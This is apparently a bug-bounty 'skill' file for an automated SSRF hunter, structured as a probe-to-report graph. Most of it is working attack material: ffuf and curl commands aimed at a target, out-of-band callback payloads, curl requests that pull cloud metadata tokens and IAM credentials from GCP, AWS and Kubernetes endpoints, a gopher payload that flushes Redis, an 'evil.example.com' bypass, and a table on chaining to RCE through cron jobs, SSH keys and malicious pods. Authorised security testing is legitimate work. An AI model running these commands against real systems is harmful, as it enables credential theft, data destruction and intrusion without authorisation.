---
name: hunt-ssrf
description: "Hunt SSRF — server-side request forgery lets attackers force vulnerable servers to fetch internal resources (cloud metadata, internal APIs) or exfiltrate data via DNS. Targets: any endpoint accepting user-controlled URLs (link preview, import, webhook, screenshot). Confirm via OOB Collaborator callback proving outbound request, then retrieve internal data when possible. Severity escalates with credentials, internal admin APIs, or RCE chains."
sources: github, hackerone_public, portswigger_research, binarysecurity_research
report_count: 34
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "URL-input parameters: /api/*/preview, /api/*/fetch, /api/*/import, /api/*/webhook, /api/*/screenshot, ?url=, ?uri=, ?endpoint="
  - "Cloud-hosted infrastructure: AWS, GCP, Azure metadata services reachable"
    
  - "Internal network services: Kubernetes API, Redis, internal admin panels"
  - "Headless browser/PDF rendering contexts"
requires:
  - "target serves HTML/JSON with server-side URL fetching functionality"
  - "server runs on cloud or internal network with reachable metadata/services"
skip_if:
  - "target is API-only with no URL fetching features"
  - "all URL parameters validated against strict allowlist and no redirect following"
  - "server blocks outbound connections entirely"
related_skills:
  cloud-iam-deep: "SSRF provides entry to cloud metadata; chain to IAM privilege escalation"
  hunt-rce: "SSRF to internal Redis/gopher can lead to RCE"
  hunt-cloud-misconfig: "SSRF reaches internal cloud resources"

## GRAPH

### 1. DETECT_SSRF_SURFACE
type: probe
action: "Spider for URL-accepting parameters and fetch endpoints"
run: |
  # Find URL parameters in JS and docs
  grep -rE "(fetch|axios|get)\s*\(" --include="*.js" --include="*.ts" .
  # ffuf parameter discovery
  ffuf -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt \
    -u "https://$TARGET/api/endpoint?FUZZ=https://$SESSION_COOKIE.oast.pro" \
    -fs 0 -mc all
pass: "Found SSRF surface → 2. VALIDATE_OOB"
fail: "No SSRF surface → 5. NOT_VULNERABLE"
note: "Look for link-preview, import, webhook, screenshot features"

### 2. VALIDATE_OOB
type: detect
action: "Confirm server makes outbound request via OOB Collaborator"
run: |
  # Send collaborator payload
  curl -s -X POST "https://$TARGET/$ENDPOINT" \
    -H "Content-Type: application/json" \
    -d '{"url":"https://$SESSION_COOKIE.oast.pro"}'
  # Wait and poll interactsh (simulated)
pass: "OOB callback confirmed → 3. CONFIRM_INTERNAL_ACCESS"
fail: "No callback after 30-120s → 5. NOT_VULNERABLE"
note: "Use unique payload per test; confirm before proceeding"

### 3. CONFIRM_INTERNAL_ACCESS
type: probe
action: "Test internal cloud metadata and services"
run: |
  # GCP metadata
  curl -s -H "Metadata-Flavor: Google" \
    "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"
  # AWS IMDSv1
  curl -s "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
  # Kubernetes API
  curl -s "http://127.0.0.1:6443/api/v1/namespaces"
pass: "Internal service responded → 4. WRITE_FINDING"
fail: "No internal response → 5. NOT_VULNERABLE"
note: "Blind SSRF requires OOB confirmation; full-read yields higher severity"

### 4. WRITE_FINDING
type: report
severity: High
title: "SSRF — {endpoint} → {internal_target}"
evidence:
  - "OOB callback confirming outbound request"
  - "Internal metadata/API response (token, secrets, or internal service data)"
  - "Request flow documentation"
note: "Critical if cloud credentials exfiltrated; High for internal API access; Medium for blind SSRF only"

### 5. NOT_VULNERABLE
type: report
severity: none
action: "No SSRF confirmed. Record and move on."

## PAYLOADS

- OOB detection: `https://$SESSION_COOKIE.oast.pro`
- GCP metadata: `http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token`
- AWS IMDSv1: `http://169.254.169.254/latest/meta-data/iam/security-credentials/`
- Azure IMDS: `http://169.254.169.254/metadata/instance?api-version=2021-02-01`
- Kubernetes API: `http://127.0.0.1:6443/api/v1/namespaces`
- Redis via gopher: `gopher://127.0.0.1:6379/_*1%0d%0a$8%0d%0aflushall...`
- DNS rebinding bypass: `http://evil.example.com@169.254.169.254/`

## VALIDATION

Before reporting, confirm ALL three:
1. OOB callback proves the server made an outbound network connection on your behalf
2. Internal target is reachable and returns data/credentials distinct from external responses
3. Impact is quantifiable: cloud credentials, internal admin API access, or confirmed RCE chain

## CHAINS

| From this finding | Chain to | Combined impact |
|---|---|---|
| SSRF to cloud metadata | cloud-iam-deep | Escalate to IAM privilege escalation and cross-account role takeover |
| SSRF to internal Kubernetes API | hunt-rce | Gain cluster secrets, deploy malicious pods, achieve container escape |
| SSRF to Redis via gopher | hunt-rce | Write cron jobs, SSH keys, achieve host RCE |
| SSRF to internal admin API | hunt-cloud-misconfig | Exfiltrate confidential data, pivot to other services |

## REFERENCES

- HackerOne #2262382 (Analytics PDF SSRF → AWS metadata)
- HackerOne #341876 (Shopify Exchange screenshot SSRF → GCP metadata)
- HackerOne #1369312 (Concrete CMS DNS rebinding → AWS IAM)
- HackerOne #1960765 (Reddit Matrix link preview SSRF)
- Binary Security writeup (Azure DevOps SSRF chain)
